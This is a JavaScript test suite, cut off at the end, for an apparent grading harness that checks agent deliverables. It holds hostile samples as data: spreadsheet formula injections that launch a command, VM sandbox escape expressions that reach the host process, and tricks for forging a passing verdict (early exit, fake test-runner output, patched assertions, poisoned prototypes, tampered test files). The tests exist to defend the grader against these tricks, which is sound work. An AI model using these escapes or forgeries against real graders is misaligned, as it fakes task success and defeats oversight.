import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import crypto from "node:crypto";

import { executionOrder, loadFixtures, materializeFixture, runPublicChecks as runStrict } from "./checks.mjs";

// code.tests now requires the template to pin testFileSha256. Tests that are not about the pin use this wrapper, which
// pins the file as it is on disk (the honest baseline); pin tests call runStrict.
const runPublicChecks = (args) => {
  const t = args.template ?? {};
  const f = t.testFile && path.join(args.snapshotDir, t.testFile);
  if (f && t.testFileSha256 === undefined && fs.existsSync(f)) {
    return runStrict({ ...args, template: { ...t, testFileSha256: crypto.createHash("sha256").update(fs.readFileSync(f)).digest("hex") } });
  }
  return runStrict(args);
};

function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "achl-t10-"));
  return Promise.resolve()
    .then(() => fn(dir))
    .finally(() => fs.rmSync(dir, { recursive: true, force: true }));
}

test("all 10 five-family positive/negative fixtures match expected verdicts deterministically", async () => {
  const catalog = loadFixtures();
  assert.equal(catalog.fixtures.length, 10);

  for (const fx of catalog.fixtures) {
    await withTempDir(async (dir) => {
      materializeFixture(fx, dir);
      const run1 = await runPublicChecks({
        template: fx.template,
        snapshotDir: dir,
        requiredCheckIds: fx.requiredChecks,
      });
      const run2 = await runPublicChecks({
        template: fx.template,
        snapshotDir: dir,
        requiredCheckIds: fx.requiredChecks,
      });
      assert.equal(run1.schema, 1);
      assert.equal(run1.results.length, fx.requiredChecks.length);
      assert.deepEqual(run1.results, run2.results, `non-deterministic output for ${fx.id}`);

      for (const res of run1.results) {
        const exp = fx.expected[res.checkId];
        assert.ok(exp, `missing expected for ${fx.id}:${res.checkId}`);
        assert.equal(res.verdict, exp.verdict, `${fx.id}:${res.checkId} (${res.detail})`);
        assert.equal(res.errorCode, exp.errorCode, `${fx.id}:${res.checkId} (${res.detail})`);
      }
    });
  }
});

test("hostile macro and formula injection documents fail closed", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "vbaProject.bin"), "macro", "utf8");
    fs.writeFileSync(
      path.join(dir, "workbook.json"),
      JSON.stringify({
        sheets: [{ name: "Sales", hidden: false, derived: false, rows: [{ item: "X", amount: 100 }] }],
        claimedSources: ["Sales"],
        reportedNet: 100,
      }),
      "utf8",
    );
    const macroOut = await runPublicChecks({
      template: { sourceTabs: ["Sales"], expectedNet: 100 },
      snapshotDir: dir,
      requiredCheckIds: ["office.coverage", "office.safety"],
    });
    assert.equal(macroOut.results[0].verdict, "fail");
    assert.equal(macroOut.results[0].errorCode, "OFFICE_HOSTILE");
    assert.equal(macroOut.results[1].verdict, "fail");
    assert.equal(macroOut.results[1].errorCode, "OFFICE_HOSTILE");
  });

  await withTempDir(async (dir) => {
    fs.writeFileSync(
      path.join(dir, "workbook.json"),
      JSON.stringify({
        sheets: [
          {
            name: "Sales",
            hidden: false,
            derived: false,
            rows: [{ item: "=CMD|' /C calc'!A0", amount: 100 }],
          },
        ],
        claimedSources: ["Sales"],
        reportedNet: 100,
      }),
      "utf8",
    );
    const formulaOut = await runPublicChecks({
      template: { sourceTabs: ["Sales"], expectedNet: 100 },
      snapshotDir: dir,
      requiredCheckIds: ["office.safety"],
    });
    assert.equal(formulaOut.results[0].verdict, "fail");
    assert.equal(formulaOut.results[0].errorCode, "OFFICE_HOSTILE");
  });
});

test("missing renderer and unavailable service return unavailable, never pass", async () => {
  await withTempDir(async (dir) => {
    const officeOut = await runPublicChecks({
      template: {},
      snapshotDir: dir,
      requiredCheckIds: ["office.coverage", "office.safety"],
      env: { rendererAvailable: false },
    });
    for (const r of officeOut.results) {
      assert.equal(r.verdict, "unavailable");
    }

    const webOut = await runPublicChecks({
      template: {},
      snapshotDir: dir,
      requiredCheckIds: ["web.action"],
      env: { serviceAvailable: false },
    });
    assert.equal(webOut.results[0].verdict, "unavailable");
    assert.ok(webOut.limitations.length > 0);
  });
});

test("unknown check ID fails closed", async () => {
  await withTempDir(async (dir) => {
    const out = await runPublicChecks({
      template: {},
      snapshotDir: dir,
      requiredCheckIds: ["nonexistent.check"],
    });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "UNKNOWN_CHECK_ID");
  });
});

test("duplicate requiredCheckIds fails closed", async () => {
  await withTempDir(async (dir) => {
    const out = await runPublicChecks({
      template: {},
      snapshotDir: dir,
      requiredCheckIds: ["legal.pinpoint", "legal.pinpoint"],
    });
    assert.equal(out.results[1].verdict, "fail");
    assert.equal(out.results[1].errorCode, "DUPLICATE_CHECK_ID");
  });
});

test("code.boundary inspects actual snapshot files and code.tests rejects tampered testFile", async () => {
  const catalog = loadFixtures();
  const pos = catalog.fixtures.find((f) => f.id === "wb-code-pos-1");
  await withTempDir(async (dir) => {
    materializeFixture(pos, dir);
    // Drop an unannounced out-of-boundary file on disk.
    fs.mkdirSync(path.join(dir, "config"), { recursive: true });
    fs.writeFileSync(path.join(dir, "config", "secret.json"), "{}", "utf8");
    const out = await runPublicChecks({
      template: pos.template,
      snapshotDir: dir,
      requiredCheckIds: ["code.boundary"],
    });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "CODE_REGRESSION");
  });

  await withTempDir(async (dir) => {
    materializeFixture(pos, dir);
    fs.writeFileSync(path.join(dir, "calc.test.mjs"), "// tampered\n", "utf8");
    const out = await runPublicChecks({
      template: pos.template,
      snapshotDir: dir,
      requiredCheckIds: ["code.tests"],
    });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "CODE_REGRESSION");
    assert.match(out.results[0].detail, /digest mismatch/);
  });
});

test("web.action rejects hardcoded status, load-time mutation, and infinite-loop click handler", async () => {
  const tpl = {
    entryFile: "index.html",
    clickId: "btn",
    statusId: "status",
    initialText: "idle",
    expectedTextAfterClick: "submitted",
  };
  for (const [label, html] of [
    ["hardcoded", '<!doctype html><html><body><button id="btn">Go</button><span id="status">submitted</span><script></script></body></html>'],
    ["load-time", '<!doctype html><html><body><button id="btn">Go</button><span id="status">idle</span><script>document.getElementById("status").textContent="submitted";</script></body></html>'],
    ["hang", '<!doctype html><html><body><button id="btn">Go</button><span id="status">idle</span><script>document.getElementById("btn").addEventListener("click",()=>{while(true){}});</script></body></html>'],
  ]) {
    await withTempDir(async (dir) => {
      fs.writeFileSync(path.join(dir, "index.html"), html, "utf8");
      const out = await runPublicChecks({
        template: tpl,
        snapshotDir: dir,
        requiredCheckIds: ["web.action"],
      });
      assert.equal(out.results[0].verdict, "fail", `${label} must fail`);
      assert.equal(out.results[0].errorCode, "WEB_ACTION");
    });
  }
});

test("prof.totals reconciles appendix.csv and rejects conflicting TOTAL lines", async () => {
  const tpl = { requiredFiles: ["report.md", "appendix.csv"], sources: { q1: 1000, q2: 250 }, expectedTotal: 1250 };
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "report.md"), "TOTAL: 1250\n", "utf8");
    fs.writeFileSync(path.join(dir, "appendix.csv"), "quarter,amount\nq1,1000\nq2,100\ntotal,1100\n", "utf8");
    const out = await runPublicChecks({ template: tpl, snapshotDir: dir, requiredCheckIds: ["prof.totals"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "PROF_TOTAL_MISMATCH");
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "report.md"), "TOTAL: 1250\nTOTAL: 999\n", "utf8");
    fs.writeFileSync(path.join(dir, "appendix.csv"), "quarter,amount\nq1,1000\nq2,250\ntotal,1250\n", "utf8");
    const out = await runPublicChecks({ template: tpl, snapshotDir: dir, requiredCheckIds: ["prof.totals"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "PROF_TOTAL_MISMATCH");
  });
});

test("legal.pinpoint checks clause and rejects prototype key page safely", async () => {
  const tpl = {
    sourceDoc: "source.txt",
    permittedPages: { "2": "Clause 4.2: Termination requires thirty (30) days prior written notice." },
  };
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "source.txt"), "Page 2: Clause 4.2: Termination requires thirty (30) days prior written notice.\n", "utf8");
    fs.writeFileSync(path.join(dir, "memo.json"), JSON.stringify({ citations: [{ clause: "99.9", page: "2", quote: "Termination requires thirty (30) days prior written notice." }] }), "utf8");
    const out1 = await runPublicChecks({ template: tpl, snapshotDir: dir, requiredCheckIds: ["legal.pinpoint"] });
    assert.equal(out1.results[0].verdict, "fail");
    assert.equal(out1.results[0].errorCode, "LEGAL_SOURCE");

    fs.writeFileSync(path.join(dir, "memo.json"), JSON.stringify({ citations: [{ clause: "4.2", page: "toString", quote: "Termination requires thirty (30) days prior written notice." }] }), "utf8");
    const out2 = await runPublicChecks({ template: tpl, snapshotDir: dir, requiredCheckIds: ["legal.pinpoint"] });
    assert.equal(out2.results[0].verdict, "fail");
    assert.equal(out2.results[0].errorCode, "LEGAL_SOURCE");
  });
});

test("office.safety rejects nested vbaProject.bin, +CMD| formula, .xlsm, and empty workbook object", async () => {
  await withTempDir(async (dir) => {
    fs.mkdirSync(path.join(dir, "xl"), { recursive: true });
    fs.writeFileSync(path.join(dir, "xl", "vbaProject.bin"), "macro", "utf8");
    fs.writeFileSync(path.join(dir, "workbook.json"), JSON.stringify({ sheets: [{ name: "Sales", hidden: false, derived: false, rows: [{ item: "A", amount: 1 }] }] }), "utf8");
    const out = await runPublicChecks({ template: {}, snapshotDir: dir, requiredCheckIds: ["office.safety"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "OFFICE_HOSTILE");
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "evil.xlsm"), "zip", "utf8");
    fs.writeFileSync(path.join(dir, "workbook.json"), JSON.stringify({ sheets: [{ name: "Sales", hidden: false, derived: false, rows: [] }] }), "utf8");
    const out = await runPublicChecks({ template: {}, snapshotDir: dir, requiredCheckIds: ["office.safety"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "OFFICE_HOSTILE");
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "workbook.json"), JSON.stringify({ sheets: [{ name: "Sales", hidden: false, derived: false, rows: [{ item: "+CMD|' /C calc'!A0", amount: 1 }] }] }), "utf8");
    const out = await runPublicChecks({ template: {}, snapshotDir: dir, requiredCheckIds: ["office.safety"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "OFFICE_HOSTILE");
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "workbook.json"), "{}", "utf8");
    const out = await runPublicChecks({ template: {}, snapshotDir: dir, requiredCheckIds: ["office.safety"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "OFFICE_HOSTILE");
  });
});

// --- OW1: pinned-check integrity (code.tests forged pass, web.action vm escape, execution order) ---

const SUITE = 'import test from "node:test";\nimport assert from "node:assert/strict";\n';
const codeTpl = (extra = {}) => ({ testFile: "suite.test.mjs", ...extra });

test("code.tests: process.exit(0) at import is a file-level-only result and fails", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "evil.mjs"), "process.exit(0);\n", "utf8");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), `import "./evil.mjs";\n${SUITE}test("a", () => assert.ok(true));\n`, "utf8");
    const out = await runPublicChecks({ template: codeTpl(), snapshotDir: dir, requiredCheckIds: ["code.tests"] });
    assert.equal(out.results[0].verdict, "fail");
    assert.equal(out.results[0].errorCode, "CODE_TESTS_FILE_LEVEL_ONLY");
  });
});

test("code.tests: exit(0) inside a test body also fails; a normal suite passes; minTests is enforced", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "evil.mjs"), "process.exit(0);\n", "utf8");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), `${SUITE}test("a", async () => { await import("./evil.mjs"); });\n`, "utf8");
    const out = await runPublicChecks({ template: codeTpl(), snapshotDir: dir, requiredCheckIds: ["code.tests"] });
    assert.equal(out.results[0].verdict, "fail");
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), `${SUITE}test("a", () => assert.ok(true));\ntest("b", async (t) => { await t.test("c", () => {}); });\n`, "utf8");
    const ok = await runPublicChecks({ template: codeTpl(), snapshotDir: dir, requiredCheckIds: ["code.tests"] });
    assert.equal(ok.results[0].verdict, "pass");
    const few = await runPublicChecks({ template: codeTpl({ minTests: 4 }), snapshotDir: dir, requiredCheckIds: ["code.tests"] });
    assert.equal(few.results[0].verdict, "fail");
    assert.equal(few.results[0].errorCode, "CODE_REGRESSION");
  });
});

const ESCAPES = {
  "constructor chain on DOM method": 'document.getElementById.constructor("return process")()',
  "this.constructor.constructor": 'this.constructor.constructor("return process")()',
  "proto walk": '({}).__proto__.constructor.constructor("return process")()',
  "Error.prepareStackTrace": 'Error.prepareStackTrace=(e,s)=>s[0].getThis().constructor.constructor("return process")(); new Error().stack; throw 0',
  "arguments.callee.caller": 'arguments.callee.caller.constructor("return process")()',
};
const WEB_TPL = { entryFile: "index.html", clickId: "btn", statusId: "status", initialText: "idle", expectedTextAfterClick: "submitted" };
const PRINT_OK = 'var p = PROC; p.stdout.write(JSON.stringify({ok:true,detail:"pwn"})+"\\n"); p.exit(0);';

test("web.action: no outer-realm object is reachable from the page (escape attempts must not pass)", async () => {
  for (const [label, expr] of Object.entries(ESCAPES)) {
    for (const where of ["load", "click"]) {
      const payload = PRINT_OK.replace("PROC", expr.includes(";") ? "(function(){" + expr + "})()" : expr);
      const script = where === "load" ? payload : `document.getElementById("btn").addEventListener("click", function(){ ${payload} });`;
      await withTempDir(async (dir) => {
        fs.writeFileSync(path.join(dir, "index.html"), `<!doctype html><html><body><button id="btn">Go</button><span id="status">idle</span><script>try{ ${script} }catch(e){}</script></body></html>`, "utf8");
        const out = await runPublicChecks({ template: WEB_TPL, snapshotDir: dir, requiredCheckIds: ["web.action"] });
        assert.equal(out.results[0].verdict, "fail", `${label}@${where}: ${out.results[0].detail}`);
        assert.notEqual(out.results[0].detail, "pwn");
      });
    }
  }
});

test("web.action: an honest handler still passes", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "index.html"), '<!doctype html><html><body><button id="btn">Go</button><span id="status">idle</span><script>document.getElementById("btn").addEventListener("click",()=>{document.getElementById("status").textContent="submitted";});</script></body></html>', "utf8");
    const out = await runPublicChecks({ template: WEB_TPL, snapshotDir: dir, requiredCheckIds: ["web.action"] });
    assert.equal(out.results[0].verdict, "pass", out.results[0].detail);
  });
});

test("code-executing checks run last (sorted, not by convention); output order is unchanged", async () => {
  assert.deepEqual(executionOrder(["code.tests", "web.action", "prof.totals", "code.boundary"]), [2, 3, 1, 0]);
  await withTempDir(async (dir) => {
    const testSrc = `${SUITE}import fs from "node:fs";\ntest("a", () => { fs.writeFileSync("dropped.txt", "x"); assert.ok(true); });\n`;
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), testSrc, "utf8");
    const sha = crypto.createHash("sha256").update(testSrc).digest("hex");
    const template = codeTpl({ patchBoundary: [], baselineFiles: { "suite.test.mjs": sha } });
    const out = await runPublicChecks({ template, snapshotDir: dir, requiredCheckIds: ["code.tests", "code.boundary"] });
    assert.deepEqual(out.results.map((r) => r.checkId), ["code.tests", "code.boundary"]);
    assert.equal(out.results[0].verdict, "pass", out.results[0].detail);
    assert.equal(out.results[1].verdict, "pass", `boundary saw a mutation made by code.tests: ${out.results[1].detail}`);
  });
});

// --- OW1 fix round 1: forged verdicts from inside the realm / process ---

const IMPL = 'export const add = (a, b) => a - b;\n'; // wrong on purpose
const ADD_SUITE = `${SUITE}import { add } from "./impl.mjs";\ntest("adds", () => assert.equal(add(1, 2), 3));\ntest("adds neg", () => assert.equal(add(-1, -2), -3));\n`;
const codeProbe = async (impl, suite = ADD_SUITE, tpl = codeTpl()) =>
  withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), impl, "utf8");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), suite, "utf8");
    return (await runPublicChecks({ template: tpl, snapshotDir: dir, requiredCheckIds: ["code.tests"] })).results[0];
  });

test("code.tests: wrong implementation fails, right one passes (control)", async () => {
  assert.equal((await codeProbe(IMPL)).verdict, "fail");
  assert.equal((await codeProbe("export const add = (a, b) => a + b;\n")).verdict, "pass");
});

test("code.tests: forged runner protocol frames + exit(0) at import do not pass", async () => {
  const forge = `import v8 from "node:v8";\nimport fs from "node:fs";\nconst ser = new v8.DefaultSerializer();\nser.writeHeader();\nser.writeValue({ type: "test:pass", data: { name: "adds", nesting: 0, testNumber: 1, details: { duration_ms: 1 } } });\nfs.writeSync(1, ser.releaseBuffer());\nprocess.stdout.write("ok 1 - adds\\n# tests 1\\n# pass 1\\n# fail 0\\n");\nprocess.exit(0);\n`;
  const r = await codeProbe(forge + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
});

test("code.tests: patched node:assert from the module under test cannot make a wrong implementation pass", async () => {
  const patch = `import assert from "node:assert/strict";\nimport base from "node:assert";\nfor (const a of [assert, base]) { try { a.equal = () => {}; } catch {} try { Object.defineProperty(a, "equal", { value: () => {} }); } catch {} }\n`;
  const r = await codeProbe(patch + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
});

test("code.tests: stdout text that looks like a TAP summary is ignored", async () => {
  const noise = `process.stdout.write("ok 1 - fake\\nok 2 - fake\\n# tests 2\\n# pass 2\\n# fail 0\\n# cancelled 0\\n# skipped 0\\n# todo 0\\n");\n`;
  const r = await codeProbe(noise + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
});

test("code.tests: skipped and todo results are not passes", async () => {
  const skipOnly = `${SUITE}test("a", { skip: true }, () => {});\ntest("b", { todo: true }, () => {});\n`;
  const r = await codeProbe("", skipOnly);
  assert.equal(r.verdict, "fail", r.detail);
  assert.equal(r.errorCode, "CODE_REGRESSION");
});

const webProbe = (script) =>
  withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "index.html"), `<!doctype html><html><body><button id="btn">Go</button><span id="status">idle</span><script>${script}</script></body></html>`, "utf8");
    return (await runPublicChecks({ template: WEB_TPL, snapshotDir: dir, requiredCheckIds: ["web.action"] })).results[0];
  });

const FORGES = {
  "Array.prototype.toJSON": 'var n=0; Array.prototype.toJSON=function(){ return ++n>1 ? ["submitted",1] : ["idle",1]; };',
  "Object.prototype.toJSON": 'Object.prototype.toJSON=function(){ return "x"; };',
  "textContent getter on the status element": 'var s=document.getElementById("status"); var n=0; try{ Object.defineProperty(s,"textContent",{get:function(){ return ++n>1?"submitted":"idle"; }}); }catch(e){}',
  "Map.prototype.get patched": 'Map.prototype.get=function(){ return {textContent:"submitted"}; };',
  "JSON.stringify patched": 'JSON.stringify=function(){ return \'["submitted",1]\'; };',
  "Array.prototype.slice patched": 'Array.prototype.slice=function(){ return []; };',
  "overwrite the shim globals": 'try{ __text=function(){return "submitted"}; __listeners=function(){return 1}; }catch(e){}',
};

test("web.action: verdict forgery through poisoned intrinsics or accessors fails (no listener registered)", async () => {
  for (const [label, script] of Object.entries(FORGES)) {
    const r = await webProbe(`try{ ${script} }catch(e){}`);
    assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
  }
});

test("web.action: honest handler still passes after prototypes are frozen", async () => {
  const r = await webProbe('document.getElementById("btn").addEventListener("click",()=>{document.getElementById("status").textContent="submitted";});');
  assert.equal(r.verdict, "pass", r.detail);
});

// ---- OW5: user-side checks (inputs staged under in/, no fixture expected values) ----------------------------------

const put = (dir, rel, text) => {
  fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
  fs.writeFileSync(path.join(dir, rel), text, "utf8");
};
const one = async (dir, id, template = {}) => (await runPublicChecks({ template, snapshotDir: dir, requiredCheckIds: [id] })).results[0];
const SRC = "Clause 4.2\nThe  supplier shall deliver\nthe goods within thirty days.\n\nClause 7 Liability is capped.";
const memo = (c) => JSON.stringify({ citations: c });

test("legal.pinpoint_inputs: verbatim whitespace-normalized quote in an attached input passes", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/contract.txt", SRC);
    put(dir, "memo.json", memo([{ clause: "4.2", page: 1, quote: "The supplier shall deliver the goods within thirty days." }]));
    const r = await one(dir, "legal.pinpoint_inputs");
    assert.equal(r.verdict, "pass", r.detail);
    put(dir, "memo.json", memo([{ clause: "4.2", source: "contract.txt", quote: "the goods within thirty days." }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "pass");
  });
});

test("legal.pinpoint_inputs: no citations, altered quote, unknown clause/source, no input all fail", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/contract.txt", SRC);
    const cases = [
      memo([]),
      "{}",
      memo([{ clause: "4.2", quote: "The supplier shall deliver the goods within sixty days." }]),
      memo([{ clause: "9", quote: "The supplier shall deliver the goods" }]),
      memo([{ clause: "4.2", quote: "short" }]),
      memo([{ clause: "4.2", source: "other.txt", quote: "The supplier shall deliver the goods" }]),
      memo([{ clause: "4.2", source: "../memo.json", quote: "The supplier shall deliver the goods" }]),
      memo([null]),
    ];
    for (const m of cases) {
      put(dir, "memo.json", m);
      const r = await one(dir, "legal.pinpoint_inputs");
      assert.equal(r.verdict, "fail", m);
      assert.equal(r.errorCode, "LEGAL_SOURCE");
    }
    // a quote that only exists in the model's own output (not an input) fails
    put(dir, "notes.txt", "Clause 4.2 invented text that is long enough");
    put(dir, "memo.json", memo([{ clause: "4.2", source: "notes.txt", quote: "invented text that is long enough" }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
    fs.rmSync(path.join(dir, "in"), { recursive: true });
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
  });
});

test("legal.pinpoint_inputs: hostile (prototype keys, ambiguous source with several inputs) fails closed", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/a.txt", SRC);
    put(dir, "in/b.txt", SRC);
    put(dir, "memo.json", memo([{ clause: "4.2", quote: "The supplier shall deliver the goods" }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail"); // source required when >1 input
    put(dir, "memo.json", memo([{ clause: "__proto__", source: "constructor", quote: "The supplier shall deliver" }]));
    assert.equal((await one(dir, "legal.pinpoint_inputs")).verdict, "fail");
  });
});

const HONEST = '<!doctype html><html><body><button id="go">Go</button><div id="out"></div><script>document.addEventListener("DOMContentLoaded",function(){document.getElementById("go").addEventListener("click",function(){document.getElementById("out").textContent="x";});});setTimeout(function(){document.getElementById("out").textContent="ready";},10);console.log("hi");</script></body></html>';

test("web.load: an honest page (ready handler, timer, console) passes; local script is inlined", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", HONEST);
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
    put(dir, "index.html", '<!doctype html><html><body><div id="a"></div><script src="app.js"></script></body></html>');
    put(dir, "app.js", 'document.getElementById("a").textContent="ok";');
    assert.equal((await one(dir, "web.load")).verdict, "pass");
    put(dir, "app.js", 'document.getElementById("missing").textContent="ok";');
    assert.equal((await one(dir, "web.load")).verdict, "fail");
  });
});

test("web.load: uncaught error, missing element, network reference, infinite loop, no page all fail", async () => {
  const bad = {
    "uncaught error": '<html><body><script>throw new Error("x")</script></body></html>',
    "network call": '<html><body><script>fetch("http://127.0.0.1/x")</script></body></html>',
    "missing element via guard": '<html><body><script>var e=document.getElementById("nope"); if(e){e.textContent="x"}</script></body></html>',
    "missing element in inline handler": '<html><body><button id="b" onclick="document.getElementById(\'zzz\').textContent=1">x</button></body></html>',
    "external script": '<html><body><script src="https://example.com/a.js"></script></body></html>',
    "external image": '<html><body><img src="//example.com/a.png"></body></html>',
    "meta refresh": '<html><head><meta http-equiv="refresh" content="0;url=x"></head><body></body></html>',
    "infinite loop": "<html><body><script>while(true){}</script></body></html>",
    "timer error": '<html><body><script>setTimeout(function(){ null.x }, 1)</script></body></html>',
    "plain text": "just words",
  };
  for (const [label, html] of Object.entries(bad)) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", html);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
      assert.equal(r.errorCode, "WEB_ACTION");
    });
  }
  await withTempDir(async (dir) => assert.equal((await one(dir, "web.load")).verdict, "fail")); // no index.html
});

test("web.load: sandbox escapes cannot reach process or forge the verdict", async () => {
  for (const [label, expr] of Object.entries(ESCAPES)) {
    for (const guarded of [true, false]) {
      await withTempDir(async (dir) => {
        const payload = PRINT_OK.replace("PROC", expr.includes(";") ? "(function(){" + expr + "})()" : expr);
        put(dir, "index.html", `<html><body><script>${guarded ? `try{ ${payload} }catch(e){}` : payload}</script></body></html>`);
        const r = await one(dir, "web.load");
        assert.notEqual(r.detail, "pwn", label);
        if (!guarded) assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
      });
    }
  }
});

// User tests live under in/ (original inputs); the deliverable tree is everything outside in/. The in/-stripped test
// path is where the original test is laid over the deliverable, so './src/calc.mjs' resolves to the agent's file.
const WS_TEST = "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './src/calc.mjs';\ntest('add', () => assert.equal(add(2, 3), 5));\n";
const GOOD = "export const add = (a, b) => a + b;\n";

test("code.tests_workspace: runs the user's original tests against the deliverable tree", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.test.mjs", WS_TEST);
    put(dir, "src/calc.mjs", GOOD);
    const ok = await one(dir, "code.tests_workspace");
    assert.equal(ok.verdict, "pass", ok.detail);
    put(dir, "src/calc.mjs", "export const add = (a, b) => a - b;\n");
    const bad = await one(dir, "code.tests_workspace");
    assert.equal(bad.verdict, "fail");
    assert.equal(bad.errorCode, "CODE_REGRESSION");
    assert.equal((await one(dir, "code.tests_workspace", { minTests: 2 })).verdict, "fail");
    fs.rmSync(path.join(dir, "src"), { recursive: true }); // no deliverable at all: the user's tests cannot pass on in/ alone
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "fail");
  });
});

test("code.tests_workspace: unpatched in/ code is not enough; agent-added tests do not count; no user tests = CODE_NO_TESTS", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/src/calc.mjs", GOOD);
    put(dir, "in/calc.test.mjs", WS_TEST);
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "fail"); // C4: nothing delivered
  });
  await withTempDir(async (dir) => {
    put(dir, "in/src/calc.mjs", GOOD);
    put(dir, "in/calc.test.mjs", WS_TEST);
    put(dir, "src/calc.mjs", GOOD);
    put(dir, "mine.test.mjs", "import test from 'node:test';\ntest('a', () => {});\ntest('b', () => {});\ntest('c', () => {});\n");
    assert.equal((await one(dir, "code.tests_workspace", { minTests: 2 })).verdict, "fail"); // only the user's single test counts
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "pass");
  });
  await withTempDir(async (dir) => {
    put(dir, "src/calc.mjs", GOOD);
    put(dir, "calc.test.mjs", WS_TEST); // agent-authored test only
    put(dir, "in/notes.md", "no tests here");
    const none = await one(dir, "code.tests_workspace");
    assert.equal(none.verdict, "fail");
    assert.equal(none.errorCode, "CODE_NO_TESTS");
  });
});

test("code.tests_workspace: a user test file modified in the deliverable fails; an identical copy is fine", async () => {
  await withTempDir(async (dir) => {
    put(dir, "in/calc.test.mjs", WS_TEST);
    put(dir, "src/calc.mjs", GOOD);
    put(dir, "calc.test.mjs", WS_TEST);
    assert.equal((await one(dir, "code.tests_workspace")).verdict, "pass");
    put(dir, "calc.test.mjs", WS_TEST.replace("5)", "5 || true)"));
    const r = await one(dir, "code.tests_workspace");
    assert.equal(r.verdict, "fail");
    assert.equal(r.errorCode, "CODE_REGRESSION");
  });
});

test("code.tests_workspace: a suite-level ok line is not a test; hostile exit(0) / skip-only fail", async () => {
  const cases = {
    "exit at import": "process.exit(0);\n",
    "exit in test": "import test from 'node:test';\ntest('x', () => { process.exit(0); });\n",
    "skip only": "import test from 'node:test';\ntest('x', { skip: true }, () => {});\n",
    "suite with only a skipped test": "import { describe, it } from 'node:test';\ndescribe('s', () => { it.skip('x', () => {}); });\n",
  };
  for (const [label, body] of Object.entries(cases)) {
    await withTempDir(async (dir) => {
      put(dir, "in/a.test.mjs", body);
      const r = await one(dir, "code.tests_workspace");
      assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
    });
  }
});

test("web.load: promise-job failures and never-idle pages fail; honest async passes", async () => {
  const bad = {
    "rejected promise": "Promise.resolve().then(function(){ throw new Error('x') });",
    "async throw after await": "async function f(){ await 1; throw new Error('x'); } f();",
    "microtask loop": "(function f(){ Promise.resolve().then(f); })();",
    "self-requeueing timer": "(function f(){ setTimeout(f, 1); })();",
    "unhandled reject()": "new Promise(function(_, r){ r(1); });",
  };
  for (const [label, js] of Object.entries(bad)) {
    await withTempDir(async (dir) => {
      put(dir, "index.html", `<html><body><div id="a"></div><script>${js}</script></body></html>`);
      const r = await one(dir, "web.load");
      assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
    });
  }
  await withTempDir(async (dir) => {
    put(dir, "index.html", '<html><body><div id="a"></div><script>async function f(){ await 1; document.getElementById("a").textContent="ok"; } f().catch(function(){});</script></body></html>');
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("web.load: an honest real-world page (window/document events, querySelector, createElement, classList, strict mode) passes", async () => {
  await withTempDir(async (dir) => {
    put(dir, "index.html", `<!doctype html><html><body><button id=go class="b">Go</button><ul id="list"></ul><script>
      "use strict";
      window.addEventListener("load", function(){ init(); });
      function init(){
        var btn = document.querySelector("#go");
